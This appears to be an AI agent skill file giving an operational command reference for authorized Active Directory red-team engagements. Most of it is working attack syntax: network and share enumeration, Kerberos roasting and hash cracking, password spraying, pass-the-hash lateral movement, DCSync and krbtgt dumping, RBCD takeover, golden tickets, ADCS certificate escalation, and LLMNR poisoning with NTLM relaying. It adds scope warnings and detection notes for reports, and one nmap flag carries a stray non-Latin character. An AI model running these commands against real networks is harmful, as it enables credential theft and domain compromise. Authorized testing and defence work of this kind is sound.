---
name: offensive-tooling-ref
description: >-
  Operational command reference for authorized internal AD / network red-team
  engagements. Working syntax for the Impacket suite, NetExec/CrackMapExec,
  Rubeus, PowerView, Certipy (ADCS), Responder, kerbrute, evil-winrm, and
  hashcat/john cracking. Use when running or scripting these tools, chaining an
  authorized attack path, or turning a BloodHound finding into concrete commands.
  Authorized engagements only: confirm scope exists; never use for mass targeting,
  DoS, or against systems the user is not permitted to test.
---

# Offensive tooling reference (authorized engagements)

For contracted pentests, red-team ops, and CTFs the user is permitted to run. The
user (`geo2x`) is an authorized security professional; this is their working
reference. Keep output engagement-ready: real commands, note what is loud, pair
findings with remediation when writing them up. Do **not** produce content for
mass/untargeted attacks, denial of service, or targets outside a stated scope.

Installed on this machine: Impacket scripts (`/usr/bin/*.py`), `nmap`, `hashcat`,
`john`. Install the rest with `pipx`:
`pipx install impacket certipy-ad netexec` and `pipx install bloodhound` (or use
`bloodhound-ce-python`); `kerbrute` and `evil-winrm` from their releases/gems;
`responder` from GitHub.

Convention below: `$DC` = DC IP/host, `$DOMAIN` = FQDN, `$USER`/`$PASS` creds,
`$HASH` = NTLM, `-k` = use Kerberos ticket (`export KRB5CCNAME=ticket.ccache`).

## Recon / enumeration

```bash
# Host + service discovery (scope-limited target list)
nmap -sС -sV -Pn -p- --min-rate 2000 -iL scope.txt -oA scan   # full TCP
nmap -p 88,389,445,636,3268,5985 -iL scope.txt -oA ad-svcs     # AD-relevant

# SMB / host enumeration with NetExec (the CME successor)
nxc smb $DC -u $USER -p $PASS                     # validate creds, host info
nxc smb scope.txt -u $USER -p $PASS --shares      # readable shares (spray hosts)
nxc smb $DC -u $USER -p $PASS --users --groups    # domain users/groups
nxc smb scope.txt -u $USER -p $PASS --pass-pol    # password policy (lockout!)
nxc ldap $DC -u $USER -p $PASS --bloodhound -c all --dns-server $DC  # collect

# Null / guest checks
nxc smb $DC -u '' -p ''          ;  nxc smb $DC -u guest -p ''
```

## Credential discovery (Kerberos roasting)

```bash
# AS-REP roast (users with DONT_REQ_PREAUTH), no creds needed if you have names
GetNPUsers.py $DOMAIN/ -usersfile users.txt -dc-ip $DC -format hashcat -outputfile asrep.txt
# Kerberoast (request SPN tickets), needs any domain creds
GetUserSPNs.py $DOMAIN/$USER:$PASS -dc-ip $DC -request -outputfile kerb.txt
# Crack:
hashcat -m 18200 asrep.txt rockyou.txt      # AS-REP
hashcat -m 13100 kerb.txt rockyou.txt       # TGS / kerberoast
```

## Password spraying (respect lockout policy, check pass-pol first)

```bash
# One password across many users, slow, below lockout threshold
nxc smb $DC -u users.txt -p 'Season2026!' --no-bruteforce --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Season2026!'
```
Loud and risky: lockouts cause a DoS on real accounts. Stay one attempt under the
threshold with a margin, and clear the lockout window between sprays.

## Lateral movement / execution

```bash
# Authenticated exec (choose quietest that works)
nxc smb $TARGET -u $USER -p $PASS -x 'whoami'            # via wmiexec under hood
wmiexec.py $DOMAIN/$USER:$PASS@$TARGET                   # semi-interactive, WMI
psexec.py $DOMAIN/$USER:$PASS@$TARGET                    # SYSTEM, creates service (LOUD)
smbexec.py $DOMAIN/$USER:$PASS@$TARGET                   # service-based, no binary drop
evil-winrm -i $TARGET -u $USER -p $PASS                  # WinRM shell (needs 5985)
# Pass-the-hash: swap -p $PASS for -hashes :$HASH everywhere above, or nxc -H $HASH
```

## Credential dumping

```bash
secretsdump.py $DOMAIN/$USER:$PASS@$TARGET              # SAM + LSA + cached
secretsdump.py -just-dc $DOMAIN/$USER:$PASS@$DC         # DCSync: all domain hashes
secretsdump.py -just-dc-user krbtgt $DOMAIN/$USER:$PASS@$DC   # krbtgt for Golden Ticket
nxc smb $TARGET -u $USER -p $PASS --sam --lsa --ntds    # same via NetExec
nxc smb scope.txt -u $USER -p $PASS -M lsassy           # mass LSASS (loud, EDR-visible)
```

## Kerberos abuse (tickets, delegation)

```bash
getTGT.py $DOMAIN/$USER:$PASS -dc-ip $DC                # obtain TGT -> .ccache
export KRB5CCNAME=$USER.ccache
# Resource-based constrained delegation (RBCD): GenericWrite on a computer -> takeover
addcomputer.py -computer-name EVIL$ -computer-pass P@ss $DOMAIN/$USER:$PASS -dc-ip $DC
rbcd.py -delegate-to 'TARGET$' -delegate-from 'EVIL$' -action write $DOMAIN/$USER:$PASS
getST.py -spn cifs/target.$DOMAIN -impersonate Administrator $DOMAIN/EVIL$:P@ss -dc-ip $DC
# Golden ticket (post-domain-compromise, with krbtgt hash + domain SID)
ticketer.py -nthash $KRBTGT_HASH -domain-sid $SID -domain $DOMAIN Administrator
```
Rubeus equivalents (on Windows foothold): `Rubeus.exe kerberoast`,
`Rubeus.exe asreproast`, `Rubeus.exe s4u /impersonateuser:Administrator ...`,
`Rubeus.exe asktgt /user:.. /certificate:..` (PKINIT after ADCS).

## ADCS (Certipy): certificate escalation

```bash
certipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC -vulnerable -stdout   # find ESC1-16
# ESC1: template allows enrollee-supplied subject + client-auth EKU
certipy req -u $USER@$DOMAIN -p $PASS -ca CA-NAME -template VULN -upn administrator@$DOMAIN
certipy auth -pfx administrator.pfx -dc-ip $DC         # PKINIT -> TGT + NT hash
```

## Poisoning / MITM (Responder): internal, scoped, with care

```bash
responder -I eth0 -wd                   # capture NetNTLMv2 from LLMNR/NBT-NS/mDNS
# crack: hashcat -m 5600 captured.txt rockyou.txt
# Relay instead of crack (if SMB signing off): ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t ldaps://$DC --delegate-access --no-dump   # relay to LDAP -> RBCD
```
Poisoning touches the whole broadcast domain. Only run it on an engagement that
authorizes it, announce it to the client, and scope `-I` to the test VLAN.

## PowerView (on a Windows foothold, for reference)

```powershell
Get-DomainUser -SPN                                   # kerberoastable
Get-DomainUser -PreauthNotRequired                    # AS-REP roastable
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner'}
Find-InterestingDomainAcl -ResolveGUIDs               # dangerous ACLs
Get-NetComputer -Unconstrained                        # unconstrained delegation
Set-DomainObject -Identity victim -Set @{serviceprincipalname='x/x'}  # targeted roast
```

## Noise / OPSEC notes (for reporting, not evasion)

Report how detectable each step was so the blue team can tune detections:
`psexec.py` creates a service (Event 7045); DCSync shows as replication from a
non-DC (4662 with the replication GUID); kerberoasting is 4769 with RC4; Responder
answers name resolution for hosts that do not exist. This is for the detection
section of the report, not for defeating defenses on unauthorized targets.

See `bloodhound-ad` for which edge each of these abuses, and `pentest-report` for
writing the findings up.
